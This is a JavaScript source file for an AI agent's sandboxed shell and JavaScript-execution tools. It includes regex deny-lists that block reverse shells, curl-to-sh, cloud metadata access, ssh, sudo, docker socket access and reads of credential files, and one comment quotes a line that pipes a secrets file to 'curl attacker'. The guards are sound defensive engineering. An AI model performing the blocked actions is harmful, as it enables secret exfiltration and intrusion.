/**
 * Code-execution tools: `shell` (bash in the Docker sandbox, behind the
 * protected-path, host-secret and egress guards below) and `execute`
 * (JavaScript in a locked-down V8 isolate).
 */

import { exec } from 'child_process';
import { promisify } from 'util';
import { flag, isProd } from '../../lib/env.js';
import { isolationWaived, runAgentShellInDocker } from '../agentShellSandbox.js';
import { checkHostSecretAccess, hostSecretRefusal } from '../shellSafetyGuard.js';
import { checkShellCommand, formatRefusal, isPotentiallyDestructiveCommand } from '../protectedPathGuard.js';
import { MAX_OUTPUT_CHARS, truncateOutput } from './shared.js';

const execAsync = promisify(exec);

/**
 * Agent-owned files must not become shell exploration targets. A model can
 * otherwise read its own transcript, persist that output, then inspect the
 * newly-created result forever while each filename evades repetition checks.
 * Persisted command output remains available through bounded read_file calls.
 */
function agentInternalShellTarget(command) {
  const value = String(command);
  if (/(?:^|[\s"'`;|&()<>/])CONVERSATION(?:\.md|\.archive\.lz4)(?=$|[\s"'`;|&()<>/])/i.test(value)
      || /(?:^|[\s"'`;|&()<>/])\.conversation-history(?:\/|$|[\s"'`;|&()<>])/i.test(value)) {
    return 'transcript';
  }
  if (/(?:^|[\s"'`;|&()<>/])(?:\.codebase\/tool-results|\.tool-results)(?:\/|$|[\s"'`;|&()<>])/i.test(value)) {
    return 'tool-result';
  }
  return null;
}

/**
 * Maximum shell command timeout (ms).
 */
const MAX_TIMEOUT = 300_000; // 5 minutes

/**
 * Default shell command timeout (ms).
 */
const DEFAULT_TIMEOUT = 120_000; // 2 minutes

/**
 * Redact obvious secret material from a shell command before logging it
 * (audit B5): KEY=value pairs whose key looks secret-bearing, and bearer
 * tokens in header args. The command itself still runs unmodified.
 */
function redactCommandForLog(command, max = 160) {
  return String(command || '')
    .replace(/\b([A-Z0-9_]*(?:KEY|TOKEN|SECRET|PASSWORD|PASSWD|CREDENTIAL)[A-Z0-9_]*)=("[^"]*"|'[^']*'|\S+)/gi, '$1=[redacted]')
    .replace(/\b(authorization:\s*bearer\s+)\S+/gi, '$1[redacted]')
    .slice(0, max);
}

/**
 * Egress / lateral-movement deny-list for the `shell` tool.
 *
 * The `shell` tool normally runs inside the Docker sandbox (agentShellSandbox,
 * image codebase-build-sandbox with node/npm/git), and falls back to HOST
 * execution only when isolation is explicitly waived (dev/test). This guard is
 * belt-and-braces for the sandbox path and the primary control on the waived
 * host path: env is already stripped of secrets and a protected-path guard
 * blocks scaffold deletes; this guard blocks
 * the obvious prompt-injection exfil / lateral-movement / privilege-escalation
 * patterns before the command reaches bash.
 *
 * We deliberately do NOT block public network access — legitimate builds run
 * `npm install`, which must reach the registry. We block the internal targets
 * (host DBs, cloud metadata, link-local), raw-socket / reverse-shell tooling,
 * remote login, downloader-piped-to-shell, sensitive host-path reads, and
 * privilege escalation. Matching is substring/word-boundary on the command
 * string; it is a best-effort filter, not a sandbox (see residual risk in the
 * hardening notes).
 *
 * @param {string} command
 * @returns {{ refused: boolean, reason?: string }}
 */
function checkShellEgress(command) {
  const cmd = String(command);
  const lower = cmd.toLowerCase();

  const rules = [
    // ── Cloud instance-metadata / internal service endpoints ──────────────
    { re: /169\.254\.169\.254|169\.254\.170\.2|100\.100\.100\.200|192\.0\.0\.192|fd00:ec2/i,
      reason: 'access to a cloud instance-metadata endpoint is not allowed' },
    { re: /metadata\.google\.internal|metadata\.goog\b/i,
      reason: 'access to the GCP metadata endpoint is not allowed' },
    // Datacenter RFC1918 range that fronts the host DBs / control plane, and
    // the link-local range. Loopback is intentionally NOT blocked (previews
    // and local readiness checks use it).
    { re: /\b172\.30\.\d{1,3}\.\d{1,3}\b/,
      reason: 'access to the internal 172.30.0.0/16 host network is not allowed' },
    { re: /\b169\.254\.\d{1,3}\.\d{1,3}\b/,
      reason: 'access to the 169.254.0.0/16 link-local range is not allowed' },
    // ── Raw sockets / reverse shells ──────────────────────────────────────
    { re: /\/dev\/(tcp|udp)\//i,
      reason: 'raw /dev/tcp|/dev/udp socket access is not allowed' },
    { re: /\b(nc|ncat|netcat|socat|telnet)\b/i,
      reason: 'raw network tools (nc/ncat/netcat/socat/telnet) are not allowed' },
    { re: /\b(ba)?sh\b\s+-[a-z]*i/i,
      reason: 'interactive reverse-shell invocation is not allowed' },
    // ── Remote login / copy ───────────────────────────────────────────────
    { re: /\b(ssh|scp|sftp)\b/i,
      reason: 'remote login/copy (ssh/scp/sftp) is not allowed' },
    // ── Downloader piped straight into a shell ────────────────────────────
    { re: /\b(curl|wget|fetch)\b[^|]*\|\s*(sudo\s+)?(ba)?sh\b/i,
      reason: 'piping a downloaded script into a shell is not allowed' },
    { re: /<\(\s*(curl|wget)\b/i,
      reason: 'process-substitution of a downloaded script is not allowed' },
    // ── Privilege escalation / host tampering ─────────────────────────────
    { re: /\b(sudo|doas)\b/i, reason: 'privilege escalation (sudo/doas) is not allowed' },
    { re: /\bchmod\b[^;&|]*\+s|\bsetcap\b/i, reason: 'setuid/setcap escalation is not allowed' },
    // Match these as shell commands, not as arbitrary words inside quoted
    // source text. For example, a valid sed replacement containing
    // `import { el, mount }` must not be mistaken for a mount invocation.
    { re: /(?:^|[;&|()\n]|\b(?:then|do)\b)\s*(?:command\s+)?(?:\/(?:usr\/)?(?:s?bin)\/)?(nsenter|unshare|mount|insmod|modprobe)\b/i,
      reason: 'namespace/mount/kernel-module operations are not allowed' },
    // ── Docker breakout ───────────────────────────────────────────────────
    { re: /docker\.sock|\bdocker\b\s+(run|exec|-|create|start)|\bkubectl\b/i,
      reason: 'access to the container runtime (docker/kubectl) is not allowed' },
    // ── Sensitive host-path reads ─────────────────────────────────────────
    { re: /\/etc\/(passwd|shadow|sudoers|ssh\/)/i,
      reason: 'reading sensitive /etc files is not allowed' },
    { re: /(^|[\s'"=/])\/root\//,
      reason: 'access to /root is not allowed' },
    { re: /\/proc\/[^/\s]+\/(environ|cmdline)/i,
      reason: 'reading process environment/cmdline from /proc is not allowed' },
    { re: /(^|[\s'"=])~?\/?\.(ssh|aws|gnupg|kube|docker)\b/i,
      reason: 'access to host credential directories (.ssh/.aws/.gnupg/…) is not allowed' },
  ];

  for (const rule of rules) {
    if (rule.re.test(cmd) || rule.re.test(lower)) {
      return { refused: true, reason: rule.reason };
    }
  }
  return { refused: false };
}

/**
 * Classify an execute-sandbox failure from its specific signals, most
 * specific first. Plain substring checks misfired: any message containing
 * "allow" (e.g. "memory limit exceeded; allowed 64MB") became
 * permission_denied, and secure-exec's "CPU time limit exceeded" matched
 * nothing because the check was lowercase-only.
 */
export function classifyExecuteError(message, name = '') {
  if (name === 'SyntaxError' || /^SyntaxError\b|\bParse error\b/.test(message)) return 'syntax_error';
  // V8 aborts the isolate process (SIGTRAP/SIGILL) when it hits the heap limit.
  if (/\bmemory limit\b|\bout of memory\b|\bheap limit\b|allocation failed|killed by signal SIG(TRAP|ILL)\b/i.test(message)) {
    return 'memory_limit';
  }
  if (/\bCPU time limit\b|\btimed out\b|\btime limit exceeded\b/i.test(message)) return 'cpu_limit';
  if (/\bEACCES\b|\bEPERM\b|\bpermission denied\b|\bnot permitted\b/i.test(message)) return 'permission_denied';
  return 'runtime_error';
}

export function createShellTools(ctx) {
  const { root, sessionId, projectId, scaffoldId, log, safePath } = ctx;

  return {
    /**
     * Execute a shell command.
     *
     * IMPROVEMENT over Codex: We capture exit code, stdout, stderr, and
     * wall time in a structured format. Codex's shell tool returns a less
     * structured blob. Having the exit code on its own line helps the model
     * decide if the command succeeded.
     */
    async shell({ command, workdir, timeout_ms }, signal) {
      if (!command || typeof command !== 'string') {
        return 'Error: "command" parameter is required and must be a string.';
      }

      const internalTarget = agentInternalShellTarget(command);
      if (internalTarget) {
        log.info('shell command refused for agent-owned file', {
          sessionId,
          projectId,
          target: internalTarget,
          command: redactCommandForLog(command),
        });
        if (internalTarget === 'tool-result') {
          return 'Error: command refused — persisted tool output cannot be searched with shell. Read one specific .tool-results/result-*.txt file with read_file and offset/limit, or refine the original command. Then inspect the actual app source and make the requested source edit.';
        }
        return 'Error: command refused — CONVERSATION.md and conversation-history files are agent transcripts, not app source. Do not inspect them through tools. Read/search the actual app source and make the requested source edit.';
      }

      // Resolve working directory
      let cwd = root;
      if (workdir) {
        try {
          cwd = await safePath(root, workdir);
        } catch (err) {
          return `Error: ${err.message}`;
        }
      }

      // ── Protected-path pre-flight ───────────────────────────────────────
      // Inspect the command before it runs. If it would delete, truncate,
      // or relocate a scaffold-protected file, refuse and tell the LLM
      // exactly which file is protected and what to do instead. Same
      // protection list the post-build validator uses, applied earlier
      // so corruption never lands on disk.
      try {
        const guard = await checkShellCommand({ command, projectRoot: root, scaffoldId, cwd });
        if (guard.refused) {
          log.info('shell command refused by protected-path guard', {
            sessionId,
            projectId,
            scaffoldId,
            reason: guard.reason,
            blockedFiles: guard.blockedFiles,
          });
          return formatRefusal(guard);
        }
      } catch (guardErr) {
        // FAIL CLOSED for clearly-destructive commands: a guard bug must not
        // silently allow `rm app/page.tsx`. Non-mutating commands still run —
        // a guard crash shouldn't block `ls` / `npm run build`.
        if (isPotentiallyDestructiveCommand(command)) {
          log.error('protected-path guard threw on a destructive command — refusing (fail-closed)', {
            sessionId,
            projectId,
            error: guardErr.message,
            command: redactCommandForLog(command),
          });
          return `Error: command refused — the safety guard could not verify a potentially destructive command (${guardErr.message}). Avoid rm/mv/truncate; use edit_file or write_file to change files instead.`;
        }
        log.warn('protected-path guard threw; allowing non-destructive command', {
          sessionId,
          error: guardErr.message,
        });
      }

      // ── Egress / lateral-movement guard ─────────────────────────────────
      // The shell runs on the host with a secret-stripped env. Block the
      // obvious prompt-injection exfil / lateral-movement / privilege-
      // escalation patterns (reverse shells, curl|sh, internal host IPs,
      // cloud metadata, ssh, sudo, docker-socket, sensitive host paths)
      // before the command reaches bash. Public network access is left
      // intact so legitimate `npm install` still works.
      try {
        // Host-secret exfiltration guard (audit B2). This module sat dead —
      // imported only by its own test — while its header claimed to close
      // the `cat ../../web/.env.production | curl attacker` paths. On the
      // isolation-waived host path it is the only control; in the sandbox
      // it is belt-and-braces.
      const secretAccess = checkHostSecretAccess(command);
      if (secretAccess.refused) {
        log.warn('shell command refused by host-secret guard', {
          sessionId,
          projectId,
          reason: secretAccess.reason,
        });
        return hostSecretRefusal(secretAccess.reason);
      }

      const egress = checkShellEgress(command);
        if (egress.refused) {
          log.warn('shell command refused by egress guard', {
            sessionId,
            projectId,
            reason: egress.reason,
            command: redactCommandForLog(command),
          });
          return `Error: command refused by the egress guard — ${egress.reason}. This is a build sandbox with no access to internal hosts, cloud metadata, or credentials. Use only project-local build/test commands.`;
        }
      } catch (egressErr) {
        // A regex bug must not open the gate: fail closed.
        log.error('egress guard threw — refusing command (fail-closed)', {
          sessionId,
          error: egressErr.message,
          command: redactCommandForLog(command),
        });
        return `Error: command refused — the egress safety guard could not verify this command (${egressErr.message}).`;
      }

      // Clamp timeout
      const timeout = Math.min(
        Math.max(timeout_ms || DEFAULT_TIMEOUT, 1000),
        MAX_TIMEOUT,
      );

      const started = Date.now();

      try {
        // SECURITY: Use a safe env allowlist — no host secrets (API keys, DB creds)
        // leak into user-triggered shell commands. Only PATH/HOME/NODE_ENV are needed.
        const safeEnv = {
          PATH: process.env.PATH,
          HOME: process.env.HOME,
          USER: process.env.USER || 'builder',
          NODE_ENV: process.env.NODE_ENV || 'development',
          // Force non-interactive and disable colors for clean output
          TERM: 'dumb',
          NO_COLOR: '1',
          FORCE_COLOR: '0',
          CI: '1',
          // npm config to reduce noise
          npm_config_fund: 'false',
          npm_config_audit: 'false',
          npm_config_update_notifier: 'false',
        };

        const runOnHost = () =>
          execAsync(command, {
            cwd,
            timeout,
            maxBuffer: 2 * 1024 * 1024, // 2MB buffer
            shell: '/bin/bash',
            env: safeEnv,
            signal,
          });

        // Sandbox policy (B10): the Docker sandbox is the default everywhere and
        // is MANDATORY in production. `AGENT_SHELL_SANDBOX` can only relax this
        // in non-prod. There is deliberately no silent host fallback in prod —
        // if Docker is unavailable we refuse to run rather than execute
        // model-generated bash on the host that holds Stripe/Convex secrets.
        let stdout = '';
        let stderr = '';
        const sandboxRequired = isProd || flag('AGENT_SHELL_SANDBOX', true);

        if (sandboxRequired) {
          const sandboxResult = await runAgentShellInDocker({
            projectRoot: root,
            cwd,
            command,
            timeout,
            signal,
            sessionId,
          });
          if (sandboxResult.available) {
            stdout = sandboxResult.stdout || '';
            stderr = sandboxResult.stderr || '';
            if (sandboxResult.timedOut) {
              const elapsedT = ((Date.now() - started) / 1000).toFixed(1);
              const output = [stdout, stderr].filter(Boolean).join('\n').trim();
              return await truncateOutput(
                `${output ? output + '\n\n' : ''}Command timed out after ${elapsedT}s (limit: ${timeout / 1000}s)\nExit code: ${sandboxResult.code || 'SIGTERM'}`,
                MAX_OUTPUT_CHARS,
                root,
              );
            }
            if (sandboxResult.error) throw sandboxResult.error;
            if (sandboxResult.code !== 0) {
              const error = new Error(`Command failed with exit code ${sandboxResult.code}`);
              error.code = sandboxResult.code || 1;
              error.stdout = stdout;
              error.stderr = stderr;
              throw error;
            }
          } else if (!isolationWaived()) {
            // FAIL CLOSED: never drop to the host unless this deployment has
            // explicitly declared itself dev/test or waived isolation by name.
            // Keying this on isProd meant an unset NODE_ENV read as "not
            // production" and silently host-exec'd. bd code-yk5s.
            log.error('shell tool: sandbox required but Docker unavailable — refusing to run on host', {
              reason: sandboxResult.reason || 'docker_unavailable',
            });
            return 'Error: the shell tool is temporarily unavailable (sandbox required but the isolation runtime is not reachable). The command was NOT run.';
          } else {
            // Non-prod only: warn and fall back to host for local dev ergonomics.
            log.warn('AGENT_SHELL_SANDBOX requested but Docker unavailable — running on host (non-production only)', {
              reason: sandboxResult.reason || 'docker_unavailable',
            });
            ({ stdout, stderr } = await runOnHost());
          }
        } else {
          ({ stdout, stderr } = await runOnHost());
        }

        const elapsed = ((Date.now() - started) / 1000).toFixed(1);
        const parts = [];
        if (stdout.trim()) parts.push(stdout.trim());
        if (stderr.trim()) parts.push(`[stderr]\n${stderr.trim()}`);

        const output = parts.join('\n\n') || '(no output)';
        return await truncateOutput(`${output}\n\nExit code: 0 | Wall time: ${elapsed}s`, MAX_OUTPUT_CHARS, root);

      } catch (err) {
        const elapsed = ((Date.now() - started) / 1000).toFixed(1);

        // AbortError — propagate for cancellation
        if (err.name === 'AbortError') {
          return `Command aborted by user after ${elapsed}s`;
        }

        // Timeout
        if (err.killed) {
          const output = [err.stdout, err.stderr].filter(Boolean).join('\n').trim();
          return await truncateOutput(
            `${output ? output + '\n\n' : ''}Command timed out after ${elapsed}s (limit: ${timeout / 1000}s)\nExit code: ${err.code || 'SIGTERM'}`,
            MAX_OUTPUT_CHARS, root,
          );
        }

        // Command failed with non-zero exit
        const parts = [];
        if (err.stdout?.trim()) parts.push(err.stdout.trim());
        if (err.stderr?.trim()) parts.push(`[stderr]\n${err.stderr.trim()}`);

        const output = parts.join('\n\n') || err.message;
        return await truncateOutput(`${output}\n\nExit code: ${err.code || 1} | Wall time: ${elapsed}s`, MAX_OUTPUT_CHARS, root);
      }
    },

    /**
     * Execute JavaScript code in a secure V8 isolate sandbox.
     *
     * SECURITY: Uses secure-exec to run code in an isolated V8 context with:
     *   - No filesystem access
     *   - No network access
     *   - No environment variable access
     *   - No child process spawning
     *   - 64MB memory limit
     *   - 5-second CPU time limit
     *
     * This is the safe alternative to shell for pure computation.
     */
    async execute({ code }) {
      if (!code || typeof code !== 'string') {
        return 'Error: "code" parameter is required and must be a string.';
      }

      const startTime = Date.now();

      try {
        // Lazy-load secure-exec to avoid startup cost when tool is unused
        const { NodeRuntime, createNodeDriver, createNodeRuntimeDriverFactory } = await import('secure-exec');

        const runtime = new NodeRuntime({
          systemDriver: createNodeDriver({
            permissions: {
              fs: () => ({ allow: false }),
              network: () => ({ allow: false }),
              env: () => ({ allow: false }),
              childProcess: () => ({ allow: false }),
            },
          }),
          runtimeDriverFactory: createNodeRuntimeDriverFactory(),
          memoryLimit: 64,        // 64MB heap
          cpuTimeLimitMs: 5000,   // 5 seconds CPU time
        });

        // run() resolves with { code, exports, errorMessage }: sandbox limit
        // and permission failures arrive here, not as a rejection.
        const runResult = await runtime.run(code);
        const elapsed = ((Date.now() - startTime) / 1000).toFixed(2);
        const isRunResult = runResult !== null && typeof runResult === 'object' && 'code' in runResult;
        if (isRunResult && runResult.code !== 0) {
          const message = runResult.errorMessage || `Sandbox exited with code ${runResult.code}`;
          const errorType = classifyExecuteError(message);
          log.warn('execute FAILED', { elapsed, errorType, error: message.slice(0, 200) });
          return `Error (${errorType}): ${message.slice(0, 500)}\n\nExecution time: ${elapsed}s`;
        }
        const result = isRunResult ? runResult.exports : runResult;

        // Serialize result for the model
        let output;
        if (result === undefined) {
          output = '(no value returned — assign to module.exports to return data)';
        } else if (typeof result === 'string') {
          output = result;
        } else {
          try {
            output = JSON.stringify(result, null, 2);
          } catch {
            output = String(result);
          }
        }

        log.info('execute OK', { elapsed, resultLength: output.length });
        return await truncateOutput(`${output}\n\nExecution time: ${elapsed}s`, MAX_OUTPUT_CHARS, root);

      } catch (err) {
        const elapsed = ((Date.now() - startTime) / 1000).toFixed(2);

        // Classify the error
        const message = err.message || String(err);
        const errorType = classifyExecuteError(message, err?.name);

        log.warn('execute FAILED', { elapsed, errorType, error: message.slice(0, 200) });
        return `Error (${errorType}): ${message.slice(0, 500)}\n\nExecution time: ${elapsed}s`;
      }
    },
  };
}
